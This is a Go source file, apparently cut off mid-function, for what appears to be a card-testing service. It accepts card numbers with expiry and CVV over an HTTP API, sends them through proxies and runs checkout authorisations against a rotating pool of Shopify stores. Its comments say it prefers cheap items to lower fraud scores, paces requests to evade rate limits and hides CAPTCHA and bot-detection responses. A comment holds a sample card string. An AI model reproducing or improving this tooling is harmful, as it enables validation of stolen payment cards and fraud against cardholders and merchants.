package main

import (
	"bufio"
	"bytes"
	"context"
	crand "crypto/rand"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	fhttp "github.com/bogdanfinn/fhttp"
	"io"
	"log"
	"math"
	"math/rand"
	"net/http"
	"net/url"
	"os"
	"os/signal"
	"path/filepath"
	"regexp"
	"runtime"
	"sort"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"syscall"
	"time"
)

// SiteInfo describes one entry of the site pool.
type SiteInfo struct {
	URL        string
	VariantID  string
	Price      float64
	PriceKnown bool // false when the price came from a plain URL list

	// Key is the canonical store identity (see siteCanonKey). It is filled in
	// by the loaders so the selection hot path never has to parse a URL.
	Key string
}

// Sites pool file locations. Every path can be overridden through the
// environment so a deployment can point at its own files.
var (
	sitesFilePath     = envOrDefault("SITES_FILE", "sites.txt")
	sitesJSONPath     = envOrDefault("SITES_JSON", "sites.json")
	sitesDenyListPath = envOrDefault("SITES_DENYLIST", "sites.evicted.txt")
)

// apiCheckParams holds the resolved parameters of a single check request.
type apiCheckParams struct {
	CC          string
	Site        string
	Proxy       string
	MaxPrice    float64
	HasMaxPrice bool
}

// SiteStat holds the in-memory outcome counters of a single site.
type SiteStat struct {
	Charged  int64
	Approved int64
	Declined int64
	Errors   int64
	LastTS   int64 // unix seconds
}

// siteDenyTTLSeconds is how long a deny-list entry keeps a store out of the
// pool before it is re-admitted for another try.
//
// Evictions are triggered by codes like MERCHANDISE_OUT_OF_STOCK, which are
// often temporary: a store that restocks, re-enables its gateway or drops a
// WAF rule works again days later. Without a TTL the deny-list only grows and
// the usable pool shrinks forever. Entries written without a timestamp (the
// legacy format) stay permanent, so existing behaviour is preserved.
//
// Override with SITES_DENY_TTL_HOURS (0 = never expire).
var siteDenyTTLSeconds = func() int64 {
	if raw := strings.TrimSpace(os.Getenv("SITES_DENY_TTL_HOURS")); raw != "" {
		if v, err := strconv.ParseInt(raw, 10, 64); err == nil && v >= 0 {
			return v * 3600
		}
	}
	return 7 * 86400
}()

var (
	// apiErrMissingCC is returned when no card number could be resolved.
	apiErrMissingCC = errors.New("Missing required params: cc")
	// apiErrInvalidUnder is returned when under= is not a parsable float.
	apiErrInvalidUnder = errors.New("Invalid under= value")
)

// apiParseParams resolves the check parameters from an incoming request.
//
// Resolution order per key:
//  1. URL query parameters (r.URL.Query()).
//  2. Path-style parameters: the URL path split on "&" (Python _p fallback).
//  3. application/x-www-form-urlencoded body (r.ParseForm()).
//  4. application/json body.
//
// The card number additionally falls back to a raw scan of the query string
// for a token containing "|", which preserves the historical Go calling
// convention "/?5455122802569146|12|26|543&proxy=host:port:user:pass".
//
// The returned error is apiErrMissingCC when no CC was found and
// apiErrInvalidUnder when under= could not be parsed as a float.
func apiParseParams(r *http.Request) (apiCheckParams, error) {
	var p apiCheckParams
	if r == nil {
		return p, apiErrMissingCC
	}

	q := r.URL.Query()
	cc := strings.TrimSpace(q.Get("cc"))
	site := strings.TrimSpace(q.Get("site"))
	proxy := strings.TrimSpace(q.Get("proxy"))
	under := strings.TrimSpace(q.Get("under"))

	// Path-style fallback: "/cc=...&proxy=..."
	if cc == "" {
		cc = apiPathParam(r, "cc")
	}
	if site == "" {
		site = apiPathParam(r, "site")
	}
	if proxy == "" {
		proxy = apiPathParam(r, "proxy")
	}
	if under == "" {
		under = apiPathParam(r, "under")
	}

	// Raw query scan for a bare "NNN|mm|yy|cvv" token.
	if cc == "" {
		cc = apiRawPipeCC(r.URL.RawQuery)
	}

	// Form-encoded body.
	if strings.Contains(strings.ToLower(r.Header.Get("Content-Type")), "application/x-www-form-urlencoded") {
		if err := r.ParseForm(); err == nil {
			form := r.PostForm
			if len(form) == 0 {
				form = r.Form
			}
			if cc == "" {
				cc = strings.TrimSpace(form.Get("cc"))
			}
			if site == "" {
				site = strings.TrimSpace(form.Get("site"))
			}
			if proxy == "" {
				proxy = strings.TrimSpace(form.Get("proxy"))
			}
			if under == "" {
				under = strings.TrimSpace(form.Get("under"))
			}
		}
	}

	// JSON body.
	if strings.Contains(strings.ToLower(r.Header.Get("Content-Type")), "application/json") {
		body := apiJSONBodyParams(r)
		if cc == "" {
			cc = apiJSONScalar(body, "cc")
		}
		if site == "" {
			site = apiJSONScalar(body, "site")
		}
		if proxy == "" {
			proxy = apiJSONScalar(body, "proxy")
		}
		if under == "" {
			under = apiJSONScalar(body, "under")
		}
	}

	if cc == "" {
		return p, apiErrMissingCC
	}
	if under != "" {
		f, err := strconv.ParseFloat(under, 64)
		if err != nil {
			return p, apiErrInvalidUnder
		}
		p.MaxPrice = f
		p.HasMaxPrice = true
	}

	p.CC = cc
	p.Site = site
	p.Proxy = proxy
	return p, nil
}

const (
	// Price used when a price string cannot be parsed (mirrors the Python
	// fallback of 999999.0).
	sitePriceUnknown = 999999.0

	// Sites priced at or below this value are dropped: a $0 variant can
	// never produce a real auth (Shopify returns $0 total and the bank
	// declines with PAYMENTS_POSITIVE_AMOUNT_EXPECTED).
	siteMinUsablePrice = 0.01

	// Price tier boundaries used by the weighted pick.
	siteTierBudgetMax = 5.0  // price <= 5.0  -> budget tier
	siteTierMidMax    = 15.0 // price <= 15.0 -> mid tier, above -> high tier

	// Tier weights: budget 60%, mid 30%, high 10%. Lower price empirically
	// correlates with a higher charge ratio (smaller auth -> lower fraud
	// score), so cheap variants are over-weighted. The actual share of a tier
	// is capped by siteTierExposureCap so a small cheap tier cannot be turned
	// into the pool's rate-limit hotspot.
	siteTierBudgetWeight = 0.60
	siteTierMidWeight    = 0.30
	siteTierHighWeight   = 0.10
)

// envOrDefault returns the value of the environment variable name, or def
// when the variable is unset or blank.
func envOrDefault(name, def string) string {
	if v := strings.TrimSpace(os.Getenv(name)); v != "" {
		return v
	}
	return def
}

// loadSitePool loads the site pool from sites.json (preferred, carries the
// variant id and the price) or sites.txt (URL list), then applies the
// persistent deny-list and drops duplicate stores.
//
// A duplicate is two pool entries that reach the same storefront (http vs
// https, apex vs www, a second path). Serving the same store twice doubles its
// traffic for no gain and gets its cart rate limited sooner, so only one entry
// per canonical store is kept. The winner is chosen deterministically (shortest
// URL, then lexical) so a restart always yields the same pool.
//
// The returned map is never nil.
func loadSitePool() map[string]SiteInfo {
	pool := loadSiteInfoJSON(sitesJSONPath)
	if pool == nil {
		pool = loadSiteInfoTxt(sitesFilePath)
	}
	if pool == nil {
		pool = map[string]SiteInfo{}
	}

	denied := denyListDeniedSet()
	byKey := make(map[string]string, len(pool)) // canon key -> chosen URL
	out := make(map[string]SiteInfo, len(pool))
	dupes := 0
	for url, info := range pool {
		if denyListDeniedSite(url, denied) {
			log.Printf("[pool] site=%s dropped (deny-list)", url)
			continue
		}
		key := info.Key
		if key == "" {
			key = siteCanonKey(url)
		}
		if key == "" {
			out[url] = info
			continue
		}
		prev, seen := byKey[key]
		if !seen {
			byKey[key] = url
			out[url] = info
			continue
		}
		dupes++
		// Prefer the shorter (apex) URL, then the lexically smaller one.
		if len(url) < len(prev) || (len(url) == len(prev) && url < prev) {
			delete(out, prev)
			byKey[key] = url
			out[url] = info
		}
	}
	if dupes > 0 {
		log.Printf("[pool] dropped %d duplicate store entr(ies) (apex/www, scheme variants)", dupes)
	}
	return out
}

// Selection pacing tunables.
const (
	// siteTierExposureCap is the maximum multiple of its size-fair share a
	// price tier may absorb. A tier holding 1% of the pool but 60% of the
	// weight would receive 60x the per-site traffic of the rest of the pool;
	// that is exactly the pattern that gets carts 429'd. Capping at 3x still
	// prefers cheap stores without hammering them.
	siteTierExposureCap = 3.0

	// sitePickSpreadWindow is how long a store stays "recently handed out".
	// Inside the window its weight scales with its age, so concurrent workers
	// spread over distinct stores instead of firing at the same cart endpoint.
	sitePickSpreadWindow = int64(2 * time.Second)

	// siteQualityFloor keeps heavily penalised sites selectable: a site must
	// still be pickable when it is the only one left (no starvation).
	siteQualityFloor = 0.05

	// Error streak backoff: a site that keeps failing is put on a short,
	// self-expiring cooldown instead of being dropped forever.
	siteErrorCooldownBase = 5   // seconds for the first failure
	siteErrorCooldownMax  = 120 // seconds cap for a long failing streak

	// sitePickStatePruneAge bounds the pacing map: entries untouched for this
	// long are dropped once the map grows past the pool size.
	sitePickStatePruneAge = int64(time.Hour)
)

// Health tracker tunables (mirrors _SITE_STATS_* in the Python reference).
const (
	siteStatsMinSamples = 8     // need at least N attempts before deprioritising
	siteStatsErrorCap   = 0.60  // > 60% hard errors after MIN_SAMPLES -> skip
	siteStatsTTLSeconds = 86400 // drop stats older than 24h (rotates the pool)
)

// apiPathParam reads a parameter from the URL path, split on "&".
// This mirrors the Python _p() path-style fallback.
func apiPathParam(r *http.Request, name string) string {
	if r == nil || r.URL == nil {
		return ""
	}
	raw := strings.TrimPrefix(r.URL.Path, "/")
	for _, part := range strings.Split(raw, "&") {
		if strings.HasPrefix(part, name+"=") {
			return strings.TrimSpace(part[len(name)+1:])
		}
	}
	return ""
}

// poolHasSite reports whether the site is part of the current pool.
func poolHasSite(siteURL string) bool {
	if strings.TrimSpace(siteURL) == "" {
		return false
	}
	key := siteCanonKey(siteURL)
	for url := range siteInfos() {
		if siteURLMatches(url, siteURL) {
			return true
		}
		if key != "" && siteCanonKey(url) == key {
			return true
		}
	}
	return false
}

// Price tier identifiers used internally by the weighted pick.
const (
	siteTierBudget = iota
	siteTierMid
	siteTierHigh
)

// apiRawPipeCC scans the raw query string for the first token that contains
// a "|". A leading "key=" prefix is stripped, matching the historical Go
// behaviour ("cc=1234|12|26|999" -> "1234|12|26|999").
func apiRawPipeCC(rawQuery string) string {
	for _, part := range strings.Split(rawQuery, "&") {
		if strings.HasPrefix(part, "proxy=") {
			continue
		}
		decoded, err := url.QueryUnescape(part)
		if err != nil {
			decoded = part
		}
		decoded = strings.TrimSpace(decoded)
		if eqIdx := strings.Index(decoded, "="); eqIdx != -1 {
			pipeIdx := strings.Index(decoded, "|")
			if pipeIdx < 0 || eqIdx < pipeIdx {
				decoded = decoded[eqIdx+1:]
			}
		}
		if strings.Contains(decoded, "|") {
			return decoded
		}
	}
	return ""
}

// sitePool stores a map[string]SiteInfo. Writers replace the whole map, so
// readers never need a lock.
var sitePool atomic.Value

// siteInfos returns the current pool. The returned map is empty (non nil)
// when nothing has been stored yet. Callers must not mutate the result.
func siteInfos() map[string]SiteInfo {
	v := sitePool.Load()
	if v == nil {
		return map[string]SiteInfo{}
	}
	m, ok := v.(map[string]SiteInfo)
	if !ok || m == nil {
		return map[string]SiteInfo{}
	}
	return m
}

var (
	// denyListMu guards the deny-list cache and the deny-list file.
	denyListMu sync.Mutex
	// denyListLoaded is true once the deny-list file has been read.
	denyListLoaded bool
	// denyListSet holds the canonical store keys of denied sites and the unix
	// timestamp they were denied at (0 = legacy entry, never expires).
	denyListSet = map[string]int64{}
)

// storeSitePool stores a copy of m in the pool. The caller keeps ownership
// of its own map and may keep mutating it.
func storeSitePool(m map[string]SiteInfo) {
	cp := make(map[string]SiteInfo, len(m))
	for k, v := range m {
		cp[k] = v
	}
	sitePool.Store(cp)
}

// denyListParseLine splits a deny-list line into the site and its timestamp.
// Legacy lines carry no timestamp and yield ts 0 (permanent).
func denyListParseLine(line string) (string, int64) {
	fields := strings.Fields(line)
	if len(fields) >= 2 {
		if ts, err := strconv.ParseInt(fields[len(fields)-1], 10, 64); err == nil {
			return strings.Join(fields[:len(fields)-1], " "), ts
		}
	}
	return line, 0
}

// apiJSONBodyParams decodes the request body as a JSON object.
// A nil map is returned when the body is absent or not a JSON object.
func apiJSONBodyParams(r *http.Request) map[string]interface{} {
	if r == nil || r.Body == nil {
		return nil
	}
	dec := json.NewDecoder(io.LimitReader(r.Body, 1<<20))
	dec.UseNumber()
	var m map[string]interface{}
	if err := dec.Decode(&m); err != nil {
		return nil
	}
	return m
}

// denyListLoadLocked reads the deny-list file into the in-memory set.
// The caller must hold denyListMu.
func denyListLoadLocked() {
	if denyListLoaded {
		return
	}
	denyListLoaded = true
	f, err := os.Open(sitesDenyListPath)
	if err != nil {
		return // no deny-list file yet
	}
	defer f.Close()
	sc := bufio.NewScanner(f)
	sc.Buffer(make([]byte, 0, 64*1024), 1024*1024)
	for sc.Scan() {
		line := strings.TrimSpace(sc.Text())
		if line == "" || strings.HasPrefix(line, "#") {
			continue
		}
		site, ts := denyListParseLine(line)
		key := siteCanonKey(site)
		if key == "" {
			continue
		}
		// A permanent entry always wins over a timestamped one.
		if prev, ok := denyListSet[key]; ok && prev == 0 {
			continue
		}
		denyListSet[key] = ts
	}
}

// siteNormalizeURL normalises a site identifier: trims blanks, adds a
// "https://" scheme when missing and strips the trailing slash.
func siteNormalizeURL(raw string) string {
	u := strings.TrimSpace(raw)
	if u == "" {
		return ""
	}
	low := strings.ToLower(u)
	if !strings.HasPrefix(low, "http://") && !strings.HasPrefix(low, "https://") {
		u = "https://" + u
	}
	for strings.HasSuffix(u, "/") {
		trimmed := strings.TrimSuffix(u, "/")
		if trimmed == "" || strings.HasSuffix(trimmed, "://") {
			break
		}
		u = trimmed
	}
	return u
}

// apiJSONScalar reads a scalar value from a decoded JSON object as a string.
// Numbers are rendered without exponent so that "under" stays parsable.
func apiJSONScalar(m map[string]interface{}, key string) string {
	if m == nil {
		return ""
	}
	v, ok := m[key]
	if !ok || v == nil {
		return ""
	}
	switch t := v.(type) {
	case string:
		return strings.TrimSpace(t)
	case json.Number:
		return t.String()
	case float64:
		return strconv.FormatFloat(t, 'f', -1, 64)
	case bool:
		return strconv.FormatBool(t)
	default:
		return ""
	}
}

// siteURLMatches reports whether two site identifiers point at the same
// site. Raw equality wins; otherwise the normalised forms are compared.
func siteURLMatches(a, b string) bool {
	ta := strings.TrimSpace(a)
	tb := strings.TrimSpace(b)
	if ta == "" || tb == "" {
		return false
	}
	if ta == tb {
		return true
	}
	return siteNormalizeURL(ta) == siteNormalizeURL(tb)
}

// apiNormalizeProxy parses a proxy string into a canonical http:// URL.
//
// Accepted input formats:
//
//	host:port                     -> http://host:port
//	host:port:user:pass           -> http://user:pass@host:port
//	http://host:port              -> http://host:port
//	http://user:pass@host:port    -> http://user:pass@host:port
//
// Only the http scheme is accepted. The port must be an integer in the
// range 1-65535 and a user name is mandatory when auth is supplied.
// ":", "@" and "%" inside the password are URL-encoded.
//
// An empty input returns an empty string and no error.
func apiNormalizeProxy(raw string) (string, error) {
	p := strings.TrimSpace(raw)
	if p == "" {
		return "", nil
	}

	if i := strings.Index(p, "://"); i >= 0 {
		scheme := strings.ToLower(p[:i])
		if scheme != "http" {
			return "", fmt.Errorf("unsupported proxy scheme '%s' - only http:// is supported. Use format: ip:port:user:pass", scheme)
		}
		u, err := url.Parse(p)
		if err != nil {
			return "", fmt.Errorf("invalid proxy '%s' - %v", raw, err)
		}
		host := u.Hostname()
		if host == "" {
			return "", fmt.Errorf("invalid proxy (no hostname): '%s'", raw)
		}
		port := u.Port()
		if port == "" {
			return "", fmt.Errorf("invalid proxy (no port): '%s'", raw)
		}
		if !apiPortValid(port) {
			return "", fmt.Errorf("proxy invalid port '%s' - expected ip:port:user:pass, got: '%s'", port, raw)
		}
		if u.User != nil {
			user := u.User.Username()
			if user == "" {
				return "", fmt.Errorf("proxy missing username - expected ip:port:user:pass, got: '%s'", raw)
			}
			pass, hasPass := u.User.Password()
			if !hasPass {
				return fmt.Sprintf("http://%s@%s:%s", user, host, port), nil
			}
			return fmt.Sprintf("http://%s:%s@%s:%s", user, apiEncodeProxyPass(pass), host, port), nil
		}
		return fmt.Sprintf("http://%s:%s", host, port), nil
	}

	parts := strings.SplitN(p, ":", 4)
	switch len(parts) {
	case 4:
		host, port, user, pw := parts[0], parts[1], parts[2], parts[3]
		if host == "" {
			return "", fmt.Errorf("proxy missing host - expected ip:port:user:pass, got: '%s'", raw)
		}
		if !apiPortValid(port) {
			return "", fmt.Errorf("proxy invalid port '%s' - expected ip:port:user:pass, got: '%s'", port, raw)
		}
		if user == "" {
			return "", fmt.Errorf("proxy missing username - expected ip:port:user:pass, got: '%s'", raw)
		}
		return fmt.Sprintf("http://%s:%s@%s:%s", user, apiEncodeProxyPass(pw), host, port), nil
	case 2:
		host, port := parts[0], parts[1]
		if host == "" {
			return "", fmt.Errorf("proxy missing host - expected ip:port or ip:port:user:pass, got: '%s'", raw)
		}
		if !apiPortValid(port) {
			return "", fmt.Errorf("proxy invalid port '%s' - expected ip:port or ip:port:user:pass, got: '%s'", port, raw)
		}
		return fmt.Sprintf("http://%s:%s", host, port), nil
	default:
		return "", fmt.Errorf("invalid proxy format - expected ip:port:user:pass, got %d parts: '%s'", len(parts), raw)
	}
}

// denyListExpired reports whether an entry is past the deny TTL.
func denyListExpired(ts, now int64) bool {
	if ts <= 0 {
		return false // legacy entry: permanent
	}
	if siteDenyTTLSeconds <= 0 {
		return false // TTL disabled: permanent
	}
	return now-ts > siteDenyTTLSeconds
}

// siteCanonKey returns the canonical store identity of a site URL: the
// lowercased host without a leading "www." or a default port.
//
// Two URLs that reach the same storefront (http vs https, apex vs www,
// different paths) map to one key, so they also share health statistics,
// pacing state and deny-list entries. That matters because Shopify rate
// limits per store, not per URL: serving the same store twice in a pool
// doubles its traffic and gets its cart endpoint throttled sooner.
//
// Returns "" when the input carries no host.
func siteCanonKey(raw string) string {
	u := siteNormalizeURL(raw)
	if u == "" {
		return ""
	}
	if p, err := url.Parse(u); err == nil {
		if host := p.Hostname(); host != "" {
			host = strings.ToLower(strings.TrimSuffix(host, "."))
			return strings.TrimPrefix(host, "www.")
		}
	}
	// Fallback for anything url.Parse rejects: strip the scheme and the path.
	s := strings.ToLower(u)
	if i := strings.Index(s, "://"); i >= 0 {
		s = s[i+3:]
	}
	if i := strings.IndexAny(s, "/?#"); i >= 0 {
		s = s[:i]
	}
	if i := strings.LastIndex(s, "@"); i >= 0 {
		s = s[i+1:]
	}
	if i := strings.Index(s, ":"); i >= 0 {
		switch s[i+1:] {
		case "80", "443":
			s = s[:i]
		}
	}
	return strings.TrimPrefix(strings.TrimSuffix(s, "."), "www.")
}

// denyListDenied returns the canonical keys of the deny-list entries that are
// still in force.
func denyListDenied() []string {
	set := denyListDeniedSet()
	out := make([]string, 0, len(set))
	for k := range set {
		out = append(out, k)
	}
	return out
}

// denyListDeniedSet returns the canonical keys of the deny-list entries that
// are still in force, as a set so the startup pool scan is a map lookup per
// site instead of a scan over every evicted store.
func denyListDeniedSet() map[string]bool {
	denyListMu.Lock()
	defer denyListMu.Unlock()
	denyListLoadLocked()
	now := time.Now().Unix()
	out := make(map[string]bool, len(denyListSet))
	for k, ts := range denyListSet {
		if denyListExpired(ts, now) {
			continue
		}
		out[k] = true
	}
	return out
}

// denyListDeniedSite reports whether a site is covered by one of the given
// deny-list keys. Comparison happens on the canonical store key, so an
// eviction of "https://www.shop.com/x" also covers "shop.com".
func denyListDeniedSite(siteURL string, denied map[string]bool) bool {
	key := siteCanonKey(siteURL)
	if key == "" {
		return false
	}
	return denied[key]
}

// deniedSites returns the canonical store keys of the deny-list entries that
// are still in force (used by the /health and /stats counters).
func deniedSites() []string {
	return denyListDenied()
}

// denyListSite records a site in the persistent deny-list so it is not
// selected again until the deny TTL expires.
//
// The canonical store key and the eviction timestamp are appended to the
// deny-list file (one per line, "host <unix-ts>"). The file is only ever
// appended to, never rewritten, so no site data is lost and a concurrent
// reader never sees a half written entry.
// IO errors are logged, never fatal.
func denyListSite(siteURL string) {
	key := siteCanonKey(siteURL)
	if key == "" {
		return
	}
	now := time.Now().Unix()

	denyListMu.Lock()
	defer denyListMu.Unlock()
	denyListLoadLocked()
	if prev, ok := denyListSet[key]; ok && !denyListExpired(prev, now) {
		// Already denied and still in force: refresh the timestamp so the
		// TTL restarts from this eviction instead of the first one.
		if prev != 0 {
			denyListSet[key] = now
			denyListAppendLocked(key, now)
		}
		return
	}
	denyListSet[key] = now
	denyListAppendLocked(key, now)
}

// parsePriceFloat parses a price string such as "$19.99 USD", "9,99 USD",
// "1,299.00 USD" or "EUR 9.99". Everything that is not a digit, a comma or a
// dot is dropped. A single comma with no dot is treated as a decimal comma
// when the trailing group has exactly two digits, otherwise the commas are
// stripped. Returns 999999.0 when no number can be parsed.
func parsePriceFloat(raw string) float64 {
	for _, tok := range strings.Fields(raw) {
		if v, ok := siteParsePriceToken(tok); ok {
			return v
		}
	}
	return sitePriceUnknown
}

// siteParsePriceToken applies the tolerant numeric rules to a single token.
func siteParsePriceToken(tok string) (float64, bool) {
	var b strings.Builder
	commas := 0
	dots := 0
	for _, r := range tok {
		switch {
		case r >= '0' && r <= '9':
			b.WriteRune(r)
		case r == ',':
			commas++
			b.WriteRune(r)
		case r == '.':
			dots++
			b.WriteRune(r)
		}
	}
	num := b.String()
	if num == "" {
		return 0, false
	}
	switch {
	case commas > 0 && dots == 1:
		// thousands separator: 1,299.00 -> 1299.00
		num = strings.ReplaceAll(num, ",", "")
	case commas > 0 && dots == 0:
		// 9,99 -> 9.99 (decimal comma) but 1,299 -> 1299 (thousands)
		parts := strings.Split(num, ",")
		if len(parts[len(parts)-1]) == 2 {
			num = strings.ReplaceAll(num, ",", ".")
		} else {
			num = strings.ReplaceAll(num, ",", "")
		}
	}
	v, err := strconv.ParseFloat(num, 64)
	if err != nil {
		return 0, false
	}
	return v, true
}

// denyListAppendLocked appends one deny-list entry. The caller must hold
// denyListMu.
func denyListAppendLocked(key string, ts int64) {
	f, err := os.OpenFile(sitesDenyListPath, os.O_APPEND|os.O_CREATE|os.O_WRONLY, 0o644)
	if err != nil {
		log.Printf("[deny] cannot open %s: %v", sitesDenyListPath, err)
		return
	}
	defer f.Close()
	if _, err := f.WriteString(key + " " + strconv.FormatInt(ts, 10) + "\n"); err != nil {
		log.Printf("[deny] cannot write %s: %v", sitesDenyListPath, err)
		return
	}
	log.Printf("[deny] site=%s persisted to %s", key, sitesDenyListPath)
}

// apiPortValid reports whether the port is an integer in the range 1-65535.
func apiPortValid(port string) bool {
	n, err := strconv.Atoi(strings.TrimSpace(port))
	return err == nil && n >= 1 && n <= 65535
}

// apiEncodeProxyPass URL-encodes the characters that would break a proxy
// URL: "%" first, then ":" and "@".
func apiEncodeProxyPass(pw string) string {
	return strings.NewReplacer("%", "%25", ":", "%3A", "@", "%40").Replace(pw)
}

// apiProxyDisplay renders proxy info as "host:port - Live".
// An empty proxy renders as "Not Used". Proxies are never marked dead -
// actual errors belong in the response/code fields.
func apiProxyDisplay(proxy string) string {
	if strings.TrimSpace(proxy) == "" {
		return "Not Used"
	}
	label := ""
	if u, err := url.Parse(proxy); err == nil {
		host := u.Hostname()
		port := u.Port()
		if host != "" {
			if port != "" {
				label = host + ":" + port
			} else {
				label = host
			}
		}
	}
	if label == "" {
		if i := strings.LastIndex(proxy, "@"); i >= 0 {
			label = proxy[i+1:]
		} else {
			label = proxy
		}
	}
	return label + " - Live"
}

// siteRawToString converts a raw JSON value to its string form. Numbers keep
// their literal representation (variant ids are large integers), strings are
// unquoted, everything else yields "".
func siteRawToString(raw json.RawMessage) string {
	if len(raw) == 0 {
		return ""
	}
	s := strings.TrimSpace(string(raw))
	if s == "" || s == "null" {
		return ""
	}
	if strings.HasPrefix(s, "\"") {
		var v string
		if err := json.Unmarshal(raw, &v); err == nil {
			return v
		}
		return strings.Trim(s, "\"")
	}
	return s
}

// loadSiteInfoJSON parses a sites.json file (a JSON list of objects with the
// keys "Site", "VariantId" and "Lowest_Variant_Price") into the pool map.
// The currency is deliberately not stored: multi market stores present
// different currencies to different visitors, so the currency is always
// derived live from the negotiate response.
//
// Returns nil when the file is missing or malformed.
func loadSiteInfoJSON(path string) map[string]SiteInfo {
	data, err := os.ReadFile(path)
	if err != nil {
		return nil
	}
	var entries []json.RawMessage
	if err := json.Unmarshal(data, &entries); err != nil {
		return nil
	}
	out := make(map[string]SiteInfo, len(entries))
	for _, raw := range entries {
		var obj map[string]json.RawMessage
		if err := json.Unmarshal(raw, &obj); err != nil {
			continue // skip entry, keep the rest of the pool
		}
		site := siteNormalizeURL(siteRawToString(obj["Site"]))
		if site == "" {
			continue
		}
		vid := strings.TrimSpace(siteRawToString(obj["VariantId"]))
		if vid == "" {
			continue // a site without a variant id is unusable
		}
		price := parsePriceFloat(siteRawToString(obj["Lowest_Variant_Price"]))
		out[site] = SiteInfo{
			URL:        site,
			VariantID:  vid,
			Price:      price,
			PriceKnown: true,
			Key:        siteCanonKey(site),
		}
	}
	return out
}

// apiBotDetectCodes are anti-bot codes that are always surfaced to the
// caller as CARD_DECLINED. The raw code would leak the anti-bot mechanism.
var apiBotDetectCodes = map[string]bool{
	"CAPTCHA_REQUIRED":    true,
	"CHECKPOINT_REQUIRED": true,
	"BOT_PROTECTION":      true,
}

// apiIsBotDetect reports whether a code is an anti-bot detection code.
func apiIsBotDetect(code string) bool {
	return apiBotDetectCodes[strings.ToUpper(strings.TrimSpace(code))]
}

// apiStrVal reads a string-ish value out of a decoded JSON object.
func apiStrVal(m map[string]interface{}, key string) string {
	if m == nil {
		return ""
	}
	v, ok := m[key]
	if !ok || v == nil {
		return ""
	}
	switch t := v.(type) {
	case string:
		return t
	case json.Number:
		return t.String()
	case float64:
		return strconv.FormatFloat(t, 'f', -1, 64)
	case bool:
		return strconv.FormatBool(t)
	default:
		return ""
	}
}

// apiCheckTopLevelErrors inspects the top-level "errors" array of a GraphQL
// body and returns the error code, or "" when there is no top-level error.
func apiCheckTopLevelErrors(body string) string {
	code, _, ok := apiTopLevelError(body)
	if !ok {
		return ""
	}
	return code
}

// loadSiteInfoTxt parses a plain URL list (sites.txt). Blank lines and lines
// starting with "#" are skipped, a missing scheme is filled in.
//
// Returns nil when the file is missing.
func loadSiteInfoTxt(path string) map[string]SiteInfo {
	f, err := os.Open(path)
	if err != nil {
		return nil
	}
	defer f.Close()
	out := make(map[string]SiteInfo)
	sc := bufio.NewScanner(f)
	sc.Buffer(make([]byte, 0, 64*1024), 1024*1024)
	for sc.Scan() {
		line := strings.TrimSpace(sc.Text())
		if line == "" || strings.HasPrefix(line, "#") {
			continue
		}
		site := siteNormalizeURL(line)
		if site == "" {
			continue
		}
		out[site] = SiteInfo{
			URL:        site,
			Price:      sitePriceUnknown,
			PriceKnown: false,
			Key:        siteCanonKey(site),
		}
	}
	if sc.Err() != nil {
		return nil
	}
	return out
}

// apiTopLevelError returns the code and message of the first top-level
// GraphQL error, if any.
func apiTopLevelError(body string) (string, string, bool) {
	if strings.TrimSpace(body) == "" {
		return "", "", false
	}
	var d map[string]interface{}
	if err := json.Unmarshal([]byte(body), &d); err != nil {
		return "", "", false
	}
	errs, ok := d["errors"].([]interface{})
	if !ok || len(errs) == 0 {
		return "", "", false
	}
	first, ok := errs[0].(map[string]interface{})
	if !ok {
		return "", "", false
	}
	ext, _ := first["extensions"].(map[string]interface{})
	code := apiStrVal(ext, "code")
	if code == "" {
		code = apiStrVal(first, "code")
	}
	if code == "" {
		code = "GENERIC_ERROR"
	}
	msg := apiStrVal(ext, "localizedMessage")
	if msg == "" {
		msg = apiStrVal(first, "localizedMessage")
	}
	if msg == "" {
		msg = apiStrVal(first, "message")
	}
	return code, msg, true
}

// apiFindReceiptMap locates the receipt object inside a GraphQL body.
// It mirrors the Python navigation order:
// data.receipt, data.submitForCompletion.receipt, data.pollForReceipt.receipt.
func apiFindReceiptMap(body string) map[string]interface{} {
	if strings.TrimSpace(body) == "" {
		return nil
	}
	var d map[string]interface{}
	if err := json.Unmarshal([]byte(body), &d); err != nil {
		return nil
	}
	data, _ := d["data"].(map[string]interface{})
	if data == nil {
		return nil
	}
	receipt, _ := data["receipt"].(map[string]interface{})
	if len(receipt) == 0 {
		if sfc, ok := data["submitForCompletion"].(map[string]interface{}); ok {
			receipt, _ = sfc["receipt"].(map[string]interface{})
		}
	}
	if len(receipt) == 0 {
		if pfr, ok := data["pollForReceipt"].(map[string]interface{}); ok {
			receipt, _ = pfr["receipt"].(map[string]interface{})
		}
	}
	if len(receipt) == 0 {
		return nil
	}
	return receipt
}

// siteHealthMu guards siteStatsMap and sitePickStateMap. Selection reads both
// under one lock, so a pick and the reservation it records are atomic: two
// concurrent workers can never be handed the same store in the same instant.
var siteHealthMu sync.Mutex

// siteStatsMap holds the outcome counters, keyed by canonical store identity
// (siteCanonKey) so http/https and apex/www variants share one history.
var siteStatsMap = map[string]*SiteStat{}

// SitePickState is the short lived pacing state of one store: when it was last
// handed out and how its current error streak is cooling down. It is kept
// apart from SiteStat so /stats keeps reporting real checkout counters only.
//
// Timestamps are unix nanoseconds: concurrent workers pick milliseconds apart,
// so second resolution would make every store look equally "just used".
type SitePickState struct {
	LastPickTS    int64
	ErrorStreak   int32
	CooldownUntil int64
}

// apiExActionType extracts the action type of an ActionRequiredReceipt.
// Known Shopify action typenames and offerTypes are mapped to clean codes:
// CaptchaChallenge / CAPTCHA           -> CARD_DECLINED
// CompletePaymentChallenge / 3DS / ... -> OTP_REQUIRED
func apiExActionType(body string) string {
	if receipt := apiFindReceiptMap(body); receipt != nil {
		action, _ := receipt["action"].(map[string]interface{})
		typename := apiStrVal(action, "__typename")
		offer := apiStrVal(action, "offerType")
		if typename == "CaptchaChallenge" || offer == "CAPTCHA" {
			return "CARD_DECLINED"
		}
		switch typename {
		case "CompletePaymentChallenge", "ThreeDSecureChallenge", "OffsitePaymentChallenge":
			return "OTP_REQUIRED"
		}
		switch offer {
		case "THREE_D_SECURE", "OFFSITE", "REDIRECT":
			return "OTP_REQUIRED"
		}
		if typename != "" {
			return typename
		}
	}

	// Regex fallbacks for bodies that could not be parsed.
	if apiActionReCaptcha.MatchString(body) {
		return "CARD_DECLINED"
	}
	if apiActionRe3DS.MatchString(body) {
		return "OTP_REQUIRED"
	}
	if m := apiActionReOffer.FindStringSubmatch(body); len(m) > 1 {
		return m[1]
	}
	if m := apiActionReTypename.FindStringSubmatch(body); len(m) > 1 {
		return m[1]
